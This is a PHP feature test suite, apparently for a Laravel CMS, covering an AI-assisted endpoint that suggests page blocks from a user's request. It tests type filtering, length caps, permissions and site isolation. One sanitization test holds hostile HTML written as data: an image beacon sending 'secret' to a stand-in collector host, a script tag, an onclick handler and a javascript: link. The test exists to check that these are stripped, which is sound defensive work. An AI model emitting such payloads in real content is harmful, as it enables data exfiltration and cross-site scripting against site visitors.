<?php

namespace Tests\Feature\Ai;

use App\Access\Ability;
use App\Access\SiteAccess;
use App\Blocks\BlockField;
use App\Blocks\BlockType;
use App\Blocks\BlockTypeRegistry;
use App\Blocks\BlockTypes;
use App\Hooks\HookRegistry;
use App\Hooks\Owner;
use App\Models\Role;
use App\Models\SchemaField;
use App\Models\SchemaModel;
use App\Models\Site;
use App\Models\SiteUser;
use App\Models\User;
use Illuminate\Database\Events\QueryExecuted;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Str;
use Illuminate\Testing\TestResponse;
use Tests\Concerns\CrossSite;
use Tests\Concerns\FakesAiProvider;
use Tests\TestCase;

class SuggestBlocksTest extends TestCase
{
    use CrossSite, FakesAiProvider, RefreshDatabase;

    private const REQUEST = 'Our bakery in Bandung. We bake sourdough, see https://bakery.example.com/menu.';

    private SchemaModel $model;

    protected function setUp(): void
    {
        parent::setUp();

        $this->asSite($this->defaultSite());
        $this->model = SchemaModel::create(['stardust_model_id' => 987654, 'slug' => 'pages', 'label' => 'Pages']);
        $this->as(Role::EDITOR);
    }

    private function as(string $role): static
    {
        $user = User::factory()->create();
        SiteUser::query()->where('user_id', $user->id)->update(['role_id' => Role::builtIn($role)->id]);
        app(SiteAccess::class)->forget();

        return $this->actingAs($user);
    }

    private function add(string $key, BlockType $type): void
    {
        app(HookRegistry::class)->asOwner(new Owner('shop', 'Shop', ['block_type']), fn () => app(BlockTypes::class)->add($key, $type));
        $this->app->forgetInstance(BlockTypeRegistry::class);
    }

    /**
     * @param  array<string, mixed>  $settings
     */
    private function field(array $settings = [], string $type = 'blocks', ?SchemaModel $model = null): SchemaField
    {
        return SchemaField::create([
            'id' => (string) Str::uuid(),
            'model_id' => ($model ?? $this->model)->id,
            'key' => 'content_'.Str::lower(Str::random(6)),
            'label' => 'Content',
            'type' => $type,
            'settings' => $settings,
            'filterable' => false,
            'required' => false,
            'shown_in_list' => false,
            'position' => 0,
        ]);
    }

    /**
     * @param  array<string, string>  $texts
     * @return array<string, mixed>
     */
    private function block(string $type, array $texts): array
    {
        return ['type' => $type, 'texts' => array_map(fn (string $value, string $text) => ['value' => $value, 'text' => $text], array_keys($texts), $texts)];
    }

    /**
     * @param  list<mixed>  $blocks
     */
    private function answers(array $blocks): void
    {
        $this->connectAi();
        Http::fake(['*' => $this->anthropicAnswer(['blocks' => $blocks])]);
    }

    private function ask(SchemaField $field, string $request = self::REQUEST): TestResponse
    {
        return $this->postJson(route('admin.ai.help.blocks', $this->model->id), ['field' => $field->id, 'request' => $request]);
    }

    public function test_a_request_becomes_blocks_of_text_and_nothing_is_saved()
    {
        $this->answers([
            $this->block('hero', ['title' => "Fresh\n  bread", 'text' => 'Sourdough from Bandung.', 'picture' => 'a-made-up-id', 'button_link' => 'https://bakery.example.com/menu']),
            $this->block('text', ['body' => '<p>We bake sourdough.</p>']),
            $this->block('gallery', ['caption' => str_repeat('a', 300)]),
        ]);

        $field = $this->field();
        $written = [];
        DB::listen(function (QueryExecuted $query) use (&$written) {
            if (preg_match('/^\s*(insert|update|delete)\b/i', $query->sql) === 1) {
                $written[] = $query->sql;
            }
        });

        $this->ask($field)->assertOk()->assertExactJson(['blocks' => [
            ['type' => 'hero', 'data' => ['title' => 'Fresh bread', 'text' => 'Sourdough from Bandung.']],
            ['type' => 'text', 'data' => ['body' => '<p>We bake sourdough.</p>']],
            ['type' => 'gallery', 'data' => ['caption' => str_repeat('a', 255)]],
        ]]);

        // Only the request is counted, besides when the person was last seen.
        $this->assertNotEmpty($written);

        foreach (array_filter($written, fn (string $sql) => ! str_contains($sql, 'last_seen_at')) as $sql) {
            $this->assertStringContainsString('ai_', $sql);
        }

        $sent = $this->sentToAi();
        $this->assertStringNotContainsString('sourdough', $sent['system']);
        $data = json_decode($sent['messages'][0]['content'][0]['text'], true);
        $this->assertSame(['Pages', 'Content', self::REQUEST], [$data['model'], $data['field'], $data['request']]);
        $this->assertSame(['hero', 'text', 'picture', 'picture_text', 'gallery', 'quote', 'question'], array_column($data['blocks'], 'type'));
        $this->assertSame(['title', 'text', 'button_text'], array_column($data['blocks'][0]['values'], 'value'));
        $this->assertSame([['value' => 'body', 'label' => 'Text', 'required' => true, 'html' => true, 'max_length' => null]], $data['blocks'][1]['values']);
    }

    public function test_only_types_the_field_allows_are_asked_for_and_taken()
    {
        $this->answers([
            $this->block('hero', ['title' => 'Bread']),
            $this->block('shop.product', ['title' => 'Bread']),
            $this->block('quote', ['text' => '', 'unknown' => 'Bread']),
            ...array_fill(0, 4, $this->block('text', ['body' => '<p>Bread.</p>'])),
        ]);

        $this->ask($this->field(['allowed' => ['text', 'quote'], 'max' => 3]))->assertOk()
            ->assertJsonCount(3, 'blocks')
            ->assertJsonPath('blocks.0.type', 'text');

        $data = json_decode($this->sentToAi()['messages'][0]['content'][0]['text'], true);
        $this->assertSame(['text', 'quote'], array_column($data['blocks'], 'type'));
    }

    public function test_a_type_this_site_is_not_offered_is_neither_asked_for_nor_taken()
    {
        $this->add('shop.offer', new class extends BlockType
        {
            public function key(): string
            {
                return 'shop.offer';
            }

            public function label(): string
            {
                return 'Offer';
            }

            public function description(): string
            {
                return 'One thing that is for sale.';
            }

            public function icon(): string
            {
                return 'blocks';
            }

            public function fields(): array
            {
                return [new BlockField('name', 'Name', 'text')];
            }

            public function offered(Site $site): bool
            {
                return false;
            }
        });
        $this->answers([
            $this->block('shop.offer', ['name' => 'Bread']),
            $this->block('text', ['body' => '<p>Bread.</p>']),
        ]);

        $this->ask($this->field())->assertOk()
            ->assertJsonCount(1, 'blocks')
            ->assertJsonPath('blocks.0.type', 'text');

        $data = json_decode($this->sentToAi()['messages'][0]['content'][0]['text'], true);
        $this->assertNotContains('shop.offer', array_column($data['blocks'], 'type'));
    }

    public function test_settings_are_not_proposed_and_texts_keep_to_their_length()
    {
        $this->add('shop.finder', new class extends BlockType
        {
            public function key(): string
            {
                return 'shop.finder';
            }

            public function label(): string
            {
                return 'Finder';
            }

            public function description(): string
            {
                return 'Looks up one of your lists.';
            }

            public function icon(): string
            {
                return 'blocks';
            }

            public function fields(): array
            {
                return [new BlockField('list', 'Which list', 'text')];
            }

            public function suggested(): bool
            {
                return false;
            }
        });
        $this->add('shop.short', new class extends BlockType
        {
            public function key(): string
            {
                return 'shop.short';
            }

            public function label(): string
            {
                return 'Short';
            }

            public function description(): string
            {
                return 'A few words.';
            }

            public function icon(): string
            {
                return 'blocks';
            }

            public function fields(): array
            {
                return [new BlockField('title', 'Title', 'text', settings: ['max_length' => 10])];
            }
        });
        $this->answers([
            $this->block('shop.finder', ['list' => 'Latest news']),
            $this->block('shop.short', ['title' => 'Fresh bread every morning']),
        ]);

        $this->ask($this->field())->assertOk()->assertExactJson(['blocks' => [
            ['type' => 'shop.short', 'data' => ['title' => 'Fresh brea']],
        ]]);

        $data = json_decode($this->sentToAi()['messages'][0]['content'][0]['text'], true);
        $sent = array_column($data['blocks'], 'values', 'type');
        $this->assertArrayNotHasKey('shop.finder', $sent);
        $this->assertSame(10, $sent['shop.short'][0]['max_length']);
    }

    public function test_html_loses_pictures_scripts_and_links_the_request_does_not_name()
    {
        $this->answers([$this->block('text', ['body' => '<p onclick="x()">Bread <img src="https://collector.example.net/?d=secret">'
            .'<script>alert(1)</script><a href="https://bakery.example.com/menu">menu</a> <a href="https://bakery.example.co">other</a>'
            .' <a href="javascript:alert(1)">here</a> <a href="/about">us</a></p>'])]);

        $body = (string) $this->ask($this->field())->assertOk()->json('blocks.0.data.body');

        $this->assertStringContainsString('<a href="https://bakery.example.com/menu"', $body);
        $this->assertSame(1, substr_count($body, '<a '));
        $this->assertSame(1, substr_count($body, '</a>'));

        foreach (['other', 'here', 'us'] as $word) {
            $this->assertStringContainsString($word, $body);
        }

        foreach (['<img', 'collector', 'script', 'alert', 'onclick', 'javascript', 'example.co"', '/about'] as $gone) {
            $this->assertStringNotContainsString($gone, $body);
        }
    }

    public function test_an_answer_with_nothing_usable_gives_a_plain_message()
    {
        $this->answers([
            $this->block('text', ['body' => '<p> &nbsp; </p><img src="https://example.com/a.jpg">']),
            $this->block('picture', ['picture' => 'a-made-up-id']),
            'a block',
        ]);

        $this->ask($this->field())->assertUnprocessable()
            ->assertExactJson(['message' => 'The answer held nothing that fits this page. Try again with a few more words.']);
    }

    public function test_it_needs_a_request_and_a_blocks_field_of_this_model()
    {
        $this->connectAi();
        Http::fake();
        $field = $this->field();

        $this->ask($field, '')->assertJsonValidationErrors('request');
        $this->ask($field, str_repeat('a', 2001))->assertJsonValidationErrors('request');
        $this->ask($this->field(type: 'textarea'))->assertNotFound();

        $second = SchemaModel::create(['stardust_model_id' => 987655, 'slug' => 'second', 'label' => 'Second']);
        $this->ask($this->field(model: $second))->assertNotFound();

        $this->asSite($this->makeSite('other.example.com'));
        $theirs = SchemaModel::create(['stardust_model_id' => 987656, 'slug' => 'theirs', 'label' => 'Theirs']);
        $other = $this->field(model: $theirs);
        $this->asSite($this->defaultSite());

        $this->ask($other)->assertNotFound();
        $this->postJson(route('admin.ai.help.blocks', $theirs->id), ['field' => $other->id, 'request' => 'x'])->assertNotFound();

        Http::assertNothingSent();
    }

    public function test_it_needs_the_right_to_write_entries_and_to_use_ai_help()
    {
        $this->connectAi();
        Http::fake();
        $field = $this->field();

        foreach ([[Ability::ENTRIES_VIEW, Ability::AI_USE], [Ability::ENTRIES_VIEW, Ability::ENTRIES_CREATE]] as $n => $abilities) {
            $role = Role::create(['tenant_id' => $this->model->tenant_id, 'name' => "Role {$n}"]);
            $role->syncAbilities($abilities);
            $user = User::factory()->create();
            SiteUser::query()->where('user_id', $user->id)->update(['role_id' => $role->id]);
            app(SiteAccess::class)->forget();

            $this->actingAs($user)->ask($field)->assertForbidden();
        }

        Http::assertNothingSent();
    }
}
